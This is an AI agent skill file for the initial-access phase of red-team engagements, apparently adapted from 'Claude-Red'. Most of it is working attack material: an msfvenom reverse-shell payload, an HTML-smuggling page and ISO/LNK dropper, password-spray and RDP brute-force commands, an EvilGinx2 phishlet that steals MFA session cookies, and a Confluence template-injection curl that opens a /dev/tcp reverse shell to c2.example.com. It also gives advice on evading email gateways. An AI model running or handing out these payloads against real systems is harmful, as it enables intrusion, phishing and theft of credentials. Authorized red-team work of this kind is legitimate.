---
name: offensive-initial-access
description: 'Plans and executes the initial foothold phase of authorized red team engagements,
  covering every major entry vector mapped to MITRE ATT&CK TA0001. Addresses phishing
  delivery (Office macros, HTA, ISO/IMG containers, HTML smuggling, LNK hijacking,
  OneNote payloads), credential attacks (password spraying with spray against O365/OWA
  rate limits, credential stuffing from breach databases, MFA fatigue push-bombing),
  exposed-service exploitation (VPN/RDP brute force, public-app CVEs, Jenkins/GitLab/
  Confluence RCE), supply-chain and dependency-confusion entry, watering-hole attacks
  with browser exploitation, and physical vectors (USB drops, rogue hardware). Integrates
  GoPhish for campaign management, EvilGinx2 for transparent MFA bypass, and Nuclei/httpx
  for exposed-service scanning. The honesty gate: a payload that lands in a sandbox is
  not initial access -- only a confirmed C2 callback from a real user endpoint in scope
  counts. Use when planning an external-to-internal attack chain, selecting a delivery
  mechanism, or evaluating which initial-access vector fits the target. Activates for
  initial access, phishing payload, credential stuffing, password spray, MFA bypass,
  exposed service, supply chain, watering hole, HTML smuggling, and ISO payload.

  '
domain: cybersecurity
subdomain: red-teaming
tags:
- initial-access
- phishing
- credential-stuffing
- password-spray
- MFA-bypass
- HTML-smuggling
- watering-hole
- ATT&CK-T1566.001
- ATT&CK-T1110.003
- ATT&CK-T1190
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1566.001
- T1566.002
- T1110.003
- T1190
- T1189
- T1195.002
- T1078
related_skills:
- offensive-phishing
- offensive-social-engineering
- offensive-advanced-redteam
- offensive-edr-evasion
---
# Offensive: Initial Access

## When to Use

Use this skill when planning or executing the first stage of an external-to-internal red
team engagement -- the point where you go from zero access to a live C2 session on a user
workstation or server inside the target's perimeter. Initial access is TA0001 in MITRE
ATT&CK and the single most scrutinized phase by defenders (email gateways, EDR, proxy,
sandbox detonation).

The right vector depends on the target's exposure:

- **Phishing** -- still the highest-success vector against most organizations; choose the
  payload container (macro, ISO, LNK, HTML smuggling) based on what the email gateway
  passes and what the endpoint EDR allows.
- **Credential attacks** -- password spraying or stuffing against externally exposed
  authentication (O365, OWA, VPN, Citrix) combined with MFA bypass (EvilGinx2, push
  fatigue) when MFA is present.
- **Exposed services** -- a Jenkins, GitLab, Confluence, or VPN appliance with a known
  CVE is the fastest path in, but only if the target has one.
- **Supply chain** -- dependency confusion or upstream compromise for targets with mature
  perimeter defenses and no phishing surface.

**Authorization:** confirm the ROE covers each planned vector. Phishing real employees
requires explicit naming in scope; credential attacks against production auth may trigger
lockouts that affect business operations.

## Prerequisites

- Reconnaissance output: target email format, MX records, SPF/DKIM/DMARC policy, exposed
  services (Shodan/Censys/httpx), technology stack (from job postings and DNS).
- Phishing: GoPhish, a sending domain (aged 14+ days with SPF/DKIM), EvilGinx2 for MFA
  bypass, payload generation tooling (msfvenom, Donut, custom loaders).
- Credential attacks: a wordlist (SecLists, breach-derived), `sprayhound`/`trevorspray`/
  `o365spray` for O365, `crowbar`/`hydra` for VPN/RDP.
- Exposed services: Nuclei templates, `httpx`, Metasploit, and target-specific exploit code.

## The Initial Access Gate (read first -- non-negotiable)

**A payload that detonates in a sandbox, a spray that hits a honeypot, or a phish that only
reaches a junk mailbox is not initial access.** The discipline is: confirm a live C2 callback
from a real, in-scope user endpoint before claiming a foothold.

**NOT initial access:**
- An email that passed the gateway but was never opened -- delivery is not execution.
- A password spray that found valid creds but the account has MFA and you have no bypass --
  creds alone are not access.
- A Nuclei scan that reports "vulnerable" based on a version banner -- a banner match is a
  hypothesis, not a shell.

**IS initial access:**
- A C2 beacon calling back from an in-scope workstation after a user executed your payload.
- A credential pair (username + password + MFA bypass) used to authenticate to a VPN or
  remote desktop session, with a screenshot of the internal network.
- An RCE exploit against an exposed service that yields a reverse shell with confirmed
  command execution.

## Workflow

### Step 1 -- Reconnaissance and vector selection

```bash
# Identify email infrastructure
dig +short MX targetcorp.com
dig +short TXT targetcorp.com | grep spf
# Check DMARC policy (p=none means spoofing is viable)
dig +short TXT _dmarc.targetcorp.com

# Scan for exposed services
echo targetcorp.com | httpx -silent -status-code -title -tech-detect
nuclei -u https://vpn.targetcorp.com -t cves/ -severity critical,high

# Enumerate exposed login portals
httpx -l subdomains.txt -match-string "Sign in" -status-code -title
```

### Step 2 -- Phishing delivery (choose the right container)

Select the payload format that survives the target's email gateway and endpoint protection:

```bash
# HTML smuggling -- bypasses most email gateways because the payload is
# assembled client-side from JavaScript, not attached as a binary
# Generate with msfvenom + a custom HTML wrapper
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=c2.example.com LPORT=443 \
  -f raw -o payload.bin

# Wrap in an HTML smuggling page that reconstructs the binary via Blob + saveAs
cat > smuggle.html <<'EOF'
<html><body><script>
var b64 = "PAYLOAD_BASE64_HERE";
var bin = atob(b64);
var arr = new Uint8Array(bin.length);
for(var i=0;i<bin.length;i++) arr[i]=bin.charCodeAt(i);
var blob = new Blob([arr], {type: "application/octet-stream"});
var a = document.createElement("a");
a.href = URL.createObjectURL(blob);
a.download = "Q3-Report.iso";
a.click();
</script></body></html>
EOF
```

```bash
# ISO container with LNK -- bypasses Mark-of-the-Web on Windows 10/early 11
# Create an ISO containing a LNK that executes a DLL via rundll32
mkisofs -o delivery.iso -V "Q3 Report" payload/
# The ISO contains:
#   report.lnk -> rundll32.exe update.dll,DllMain
#   update.dll  -> your shellcode loader (see offensive-shellcode)
```

### Step 3 -- Credential attacks

```bash
# O365 password spray with rate-limit awareness
# trevorspray respects lockout thresholds and uses multiple IPs
pip install trevorspray
trevorspray -u users.txt -p 'Summer2026!' --url https://login.microsoftonline.com \
  --delay 1800   # 30-minute delay between attempts per user

# OWA / on-prem Exchange spray
python3 sprayhound.py -U users.txt -p 'Welcome1!' -d targetcorp.com \
  -t https://mail.targetcorp.com/owa

# VPN brute force (if in scope and lockout threshold is known)
crowbar -b rdp -s 10.0.0.1/32 -u admin -C passwords.txt -n 1
```

### Step 4 -- MFA bypass with EvilGinx2

```bash
# EvilGinx2 transparent reverse proxy -- captures session tokens, not just passwords
evilginx2 -p ./phishlets
# Configure an O365 phishlet
config domain login-targetcorp.com
phishlets hostname o365 login-targetcorp.com
phishlets enable o365
lures create o365
lures get-url 0   # -> the phishing URL that proxies to real O365
```

The lure URL proxies the real login page. When the user authenticates (including MFA), the
session cookie is captured. Import it into a browser to bypass MFA entirely.

### Step 5 -- Exposed service exploitation

```bash
# Scan for known CVEs on exposed infrastructure
nuclei -l external-hosts.txt -t cves/ -severity critical,high -o vulns.txt

# Example: Confluence CVE-2023-22527 (template injection -> RCE)
curl -k "https://confluence.targetcorp.com/template/aui/text-inline.vm" \
  -d "label='%2b#request.getClass().forName('java.lang.Runtime').getMethod('exec',#request.getClass().forName('[Ljava.lang.String;')).invoke(null,new String[]{'/bin/bash','-c','bash -i >& /dev/tcp/c2.example.com/443 0>&1'})+'"

# Example: Jenkins unauthenticated script console
curl -X POST "http://jenkins.targetcorp.com:8080/script" \
  --data-urlencode "script=println('id'.execute().text)"
```

## Payload Container Reference

| Container | Bypasses | Stopped by | MOTW | Notes |
|-----------|----------|-----------|------|-------|
| HTML smuggling | Email gateway attachment scan | SmartScreen, EDR on disk write | Yes (on extracted file) | Highest gateway survival rate |
| ISO/IMG | Mark-of-the-Web (Win 10) | Win 11 22H2+ patches MOTW on ISO contents | No (before patch) | Pair with LNK inside |
| Office macro (DOCM) | Nothing -- heavily monitored | VBA macro block (2022+), AMSI, sandbox | Yes | Legacy; works only on unpatched/policy-excepted orgs |
| LNK | User expectation | SmartScreen, EDR command-line inspection | Yes | Point at rundll32/mshta/powershell |
| OneNote (.one) | Email gateway (initially) | Microsoft blocked embedded files (2023+) | No | Short-lived bypass window |

## Validation Gate (before reporting)

1. **What did you actually achieve?** A live C2 callback from an in-scope endpoint (show
   the beacon check-in with hostname, user context, and timestamp), OR authenticated
   access to an internal resource (show the session/screenshot). An email delivered but
   unopened, or creds without MFA bypass, is not initial access.
2. **What does the target lose?** The initial foothold enables everything that follows
   (credential access, lateral movement, domain compromise). State the highest-impact
   chain this foothold enables, not just "we got a shell."
3. **Reproducible in scope?** The delivery mechanism, payload, sending infrastructure,
   and target endpoint are documented. The phishing pretext and lure URL are preserved
   for the report appendix.

## Key Concepts

| Term | Definition |
|------|-----------|
| **HTML smuggling** | Delivering a malicious binary by constructing it client-side from JavaScript in an HTML attachment |
| **MOTW** | Mark-of-the-Web -- a Zone.Identifier ADS that triggers SmartScreen on files downloaded from the internet |
| **EvilGinx2** | Transparent reverse proxy that captures session tokens during real authentication, bypassing MFA |
| **Password spray** | Trying one password against many accounts (avoids per-account lockout thresholds) |
| **Push fatigue** | Bombarding a user with MFA push notifications until they approve one to stop the noise |

## Tools & Systems

- **GoPhish** -- phishing campaign management (tracking, templates, sending)
- **EvilGinx2** -- transparent proxy for MFA-bypass credential capture
- **trevorspray / o365spray** -- rate-limit-aware O365 password spraying
- **Nuclei** -- template-based vulnerability scanner for exposed services
- **httpx** -- HTTP probing for exposed login portals and technology detection
- **msfvenom** -- payload generation for various formats and architectures

## Common Pitfalls

- **Spraying too fast.** Exceeding the lockout threshold locks accounts and alerts the
  SOC. Know the threshold (typically 5-10 attempts per 30 minutes) before spraying.
- **Using a fresh, uncategorized domain for phishing.** Email gateways flag uncategorized
  domains. Age the domain 14-30 days and get it categorized as "business" or "technology."
- **Sending test emails to your own inbox and declaring success.** Your inbox has no email
  gateway, no sandbox detonation, and no EDR. Test against the target's actual stack.
- **Ignoring DMARC enforcement.** If the target's DMARC policy is `p=reject` or
  `p=quarantine`, spoofing their domain fails. Use a lookalike domain instead.
- **Relying on a single vector.** Layer vectors: phish + spray + exposed-service scan.
  If one is caught, the others may succeed.

## Related Skills & Chains

- **offensive-phishing** -- the detailed phishing campaign lifecycle (infrastructure,
  templates, tracking, and delivery mechanics).
- **offensive-social-engineering** -- vishing, smishing, and physical vectors that
  complement or replace email phishing.
- **offensive-advanced-redteam** -- initial access feeds into the full red team kill chain
  (persistence, lateral movement, objective completion).
- **offensive-edr-evasion** -- the payload that lands must survive the endpoint EDR; pair
  initial-access delivery with evasion techniques.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research by MITRE ATT&CK, Kuba Gretzky (EvilGinx2), and the SpecterOps initial-access
tradecraft literature.*
